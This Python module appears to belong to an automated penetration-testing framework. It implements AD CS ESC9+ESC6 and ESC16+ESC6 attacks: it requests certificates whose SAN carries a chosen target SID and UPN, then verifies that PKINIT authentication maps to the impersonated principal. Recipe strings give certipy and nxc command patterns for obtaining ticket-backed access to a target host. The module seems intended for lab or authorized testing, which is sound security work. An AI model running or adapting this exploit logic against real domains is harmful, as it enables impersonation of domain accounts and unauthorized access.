"""ESC9/ESC16 paired with ESC6: request a SAN SID URL and prove PKINIT mapping.

These are the documented ESC6+ESC9 and ESC6+ESC16 paths for a CA that permits
requester-supplied SANs and omits the SID security extension. A certificate
request alone is not proof. Authentication output must name the requested SAN
URL SID and mapped principal, with no conflicting security-extension SID; the
issued ticket must then authenticate to the target host. The operator supplies
the target SID because the current finding schema does not carry it reliably.
Both paths remain recipe-known until exercised against the lab.
"""
from __future__ import annotations

import re

from ..recommend import ParamSpec
from ._adcs_request_common import ADCSRequestExecutor


_SID = re.compile(r"^S-1-5-21-(?:\d+-){3}\d+$", re.I)
_SAN_SID = re.compile(r"SAN URL SID:\s*['\"]?(S-1-[\d-]+)", re.I)
_MAPPED_PRINCIPAL = re.compile(r"Using principal:\s*['\"]?([^'\"\s]+)", re.I)
_SECURITY_EXTENSION = re.compile(r"Security Extension SID:\s*['\"]?S-1-", re.I)


def _sid_error(value):
    return None if isinstance(value, str) and _SID.fullmatch(value) else "must be a domain account SID"


class _WeakMappingExecutor(ADCSRequestExecutor):
    """Shared request path for an ESC6 SAN plus missing SID extension."""

    def param_specs(self, ctx, finding):
        return super().param_specs(ctx, finding) + [ParamSpec(
            name="target_sid", kind="free",
            description="SID of the principal to impersonate in the SAN URL.",
            recommended=(finding.entity or {}).get("target_sid"),
            rationale="Required to demonstrate the ESC6+missing-extension mapping path.",
            validator=_sid_error,
        )]

    def _requests(self, cfg, v):
        return [("cert_request", v["template"],
                 ["-upn", self._upn(v["impersonate"], cfg.domain),
                  "-sid", v["target_sid"]], v["impersonate"])]

    def _auth_binding_ok(self, output, cfg, v):
        san = _SAN_SID.search(output)
        principal = _MAPPED_PRINCIPAL.search(output)
        return bool(
            san and principal
            and san.group(1).casefold() == v["target_sid"].casefold()
            and principal.group(1).casefold()
            == self._upn(v["impersonate"], cfg.domain).casefold()
            and not _SECURITY_EXTENSION.search(output)
        )


class ADCSESC9Executor(_WeakMappingExecutor):
    technique = "ADCS-ESC9"
    template_default = "ESC9"
    template_description = "Enrollable client-auth template with NoSecurityExtension."
    recipe_ref = ("UNVERIFIED ADCS-ESC9 + ESC6: certipy req -template <NoSecurityExtension> "
                  "-upn <target> -sid <target SID>; auth must show SAN URL SID and "
                  "mapped target principal; nxc -k proves ticket-backed access; "
                  "destroy issued key material")


class ADCSESC16Executor(_WeakMappingExecutor):
    technique = "ADCS-ESC16"
    template_default = "User"
    template_description = "Client-auth template on a CA with SID extension globally disabled."
    recipe_ref = ("UNVERIFIED ADCS-ESC16 + ESC6: certipy req -template <client-auth> "
                  "-upn <target> -sid <target SID>; auth must show SAN URL SID and "
                  "mapped target principal; nxc -k proves ticket-backed access; "
                  "destroy issued key material")
